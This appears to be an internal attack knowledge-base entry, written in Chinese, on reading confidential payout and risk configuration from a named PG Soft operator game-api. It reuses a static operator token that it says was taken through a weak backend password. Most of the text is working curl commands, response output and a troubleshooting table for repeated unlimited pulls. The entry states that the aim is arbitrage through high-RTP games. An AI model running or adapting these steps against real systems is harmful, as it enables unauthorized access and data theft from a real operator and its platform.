# PG Soft 运营商 game-api GetGameDetails —— 静态 ot 无限读取赔付/风控商业配置

## 1. 目标形态
- 接口：`POST https://<GAME_API_HOST>/game-api/lobby/GameInfo/GetGameDetails/`
- Content-Type：`application/x-www-form-urlencoded`
- 关键字段：
  | 字段 | 含义 |
  |---|---|
  | `otk` | 运营商级静态 ot（来自运营商后台 `/web-api/login/login` 的 `d.ot`），**必填**，是身份唯一来源 |
  | `pf` | 平台号，实测 `1` 可用 |
  | `lang` | `en-US` / `zh-CN`（影响游戏名语言，不影响数值字段） |
  | `gid` | 可选，按单款游戏精查 |
- 成功响应：`{"dt":{"ldt":<ms>,"gm":[ ... 177 项 ... ]}}`
- 同族命名空间：`/game-api/lobby/GameInfo/*`（lobby 侧游戏元数据面）。

## 2. 前置条件
1. 任一自该运营商前台/后台登录的账号，登录即返回**账号级静态 ot**（重登不变）——获取方法见 kb#1180（同一目标实测 user1 弱口令）。
2. 出口能访问 `api.pgf-asqb7a.com`，且能正常通过边缘 alicfw 挑战。
3. 限速：≤0.5 req/s 稳定。

## 3. 复现步骤

### 3.1 取运营商静态 ot
```bash
API=https://api.pgf-asqb7a.com
curl -sk --noproxy '*' -X POST "$API/web-api/login/login" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'si=<subsite>&u=<user>&p=<REDACTED>'
# → {"c":"00","d":{"ot":"<REDACTED_OT>","ops":"<REDACTED_OPS>","rup":true},"m":null}
# 记录 d.ot，它就是下面要填的 otk；同账号重登返回值不变（静态）
```

### 3.2 阴性对照（必做，避免误判为「任意值可读」）
```bash
# (a) 不提交 otk → 参数校验失败
curl -sk --noproxy '*' -X POST "$API/game-api/lobby/GameInfo/GetGameDetails/" \
  -H 'Content-Type: application/x-www-form-urlencoded' --data 'pf=1&lang=en-US'
# → {"dt":null,"err":{"cd":"1034","msg":"Request is not valid - Parameters otk or olu is empty","tid":"..."}}
#    HTTP 200 / 约 117B

# (b) 伪造 otk → 上游 operator 查询失败
curl -sk --noproxy '*' -X POST "$API/game-api/lobby/GameInfo/GetGameDetails/" \
  -H 'Content-Type: application/x-www-form-urlencoded' --data 'otk=test&pf=1&lang=en-US'
# → {"dt":null,"err":{"cd":"1204","msg":"Service Warning:Failed to get operator","tid":"..."}}
#    HTTP 200 / 约 102B
```
两条对照说明：响应体小、`dt=null`、`err.cd` 非空 ⇒ 鉴权生效；只有 otk 正确才返回大包。

### 3.3 全量拉取
```bash
curl -sk --noproxy '*' -X POST "$API/game-api/lobby/GameInfo/GetGameDetails/" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'otk=<REDACTED_OT>&pf=1&lang=en-US' -o full_en.json
ls -l full_en.json; md5sum full_en.json
# 判据：HTTP 200，272378 字节，md5 5917944f2c05d01a0ebc27529c864c6a（同 operator + 同 lang 下稳定可复算）
python3 - <<'EOF'
import json
d=json.load(open('full_en.json'))
gm=d['dt']['gm']
print('games:',len(gm))
g=gm[0]
print({k:g[k] for k in ('gid','gcd','gnm','vola')})
print('rtp档数:',len(g['grtp']), g['grtp'][0])
print('hrmpi:',g['hrmpi'])
EOF
```

### 3.4 单游戏精查
```bash
curl -sk --noproxy '*' -X POST "$API/game-api/lobby/GameInfo/GetGameDetails/" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'otk=<REDACTED_OT>&gid=1&pf=1&lang=en-US'
# → HTTP 200, 1362B：{"dt":{"gm":[{"gid":1,"gnm":"Honey Trap of Diao Chan","grtp":[...],"hrmpi":[...],"vola":3}]}}
# 内容与全量包中同一 gid 逐字节一致
```

### 3.5 长期性 / 无过期验证
```bash
for i in 0 1 2; do
  curl -sk --noproxy '*' -X POST "$API/game-api/lobby/GameInfo/GetGameDetails/" \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data 'otk=<REDACTED_OT>&pf=1&lang=en-US' -o loop3_$i.json -w "%{http_code} %{size_download}\n"
  md5sum loop3_$i.json
  sleep 5
done
# → 3/3 HTTP 200 / 272378B，md5 全为 5917944f2c05d01a0ebc27529c864c6a
```

## 4. 泄露内容（商业/风控参数，非公开规则）
单运营商全量包约 272KB，含 177 款游戏，每款：
- `grtp[]`：RTP 档位数组（实测单运营商 51 档，85.64%~98.94%），每档含 `gt`（玩法，如 Default / Commission / Supersix / Tie / Pair）、`rtpt`（Min/Max 等档位名）、`v`（RTP 百分比）、`mxe`（最大曝险倍数，实测 31~25000）、`mxehr`（房屋最高赔付金额，实测 32~2,500,000,000）
- `hrmpi[]`：房屋赔付上限 profile 档（实测 30 种，12~100000）
- `vola`：波动档 1~3
- `gtg`：游戏分类（实测 203 个）
- `gid`/`gcd`（代码名）/`gnm`（游戏名）/`ldt`（数据时间戳）

这些是运营商 / 白标侧的商务与风控配置，用于反推赔付模型、找出高 RTP 机型做套利。响应体内 **不含** 钱包/充值接口线索（wallet/deposit/api 域名 grep 全零），所以本条止于信息泄露，不能顺索资金面。

## 5. 失败时的常见原因
| 现象 | 原因 |
|---|---|
| `cd=1034` `Parameters otk or olu is empty` | 没带 otk（或字段名写错，是 `otk` 不是 `ot`） |
| `cd=1204` `Failed to get operator` | otk 无效/该 ot 不属于任何启用的 operator；先回登录接口确认 ot 值 |
| `cd=1034` 但确实带了 otk | 表单编码问题：必须 `application/x-www-form-urlencoded`，JSON body 无效 |
| HTTP 000 / 连接重置 / 偶发成功 | alicfw 边缘限速丢包，不是鉴权失效；降到 5s 间隔即 3/3 |
| 200 但正文是代理页/空 | 走了本机代理，必须 `--noproxy '*'` / `trust_env=False` |
| 全量包 md5 每次不同 | 说明命中的不是同一 operator/lang，或中间有别的层在重排字段（正常应逐字节一致） |

## 6. 关联
- 前置：运营商后台弱口令拿 ot —— kb#1180（`/web-api/login/login`）。
- 同生态另一条：玩家侧 otk 重放铸会话（kb#1151），与本条是不同凭据、不同面，勿混用。

## 7. 脱敏说明
真实口令、ot/ops、otk 值入库时均已替换为 `<REDACTED>`；`md5`、字节数、字段数值为原始实测值，保留用于对照。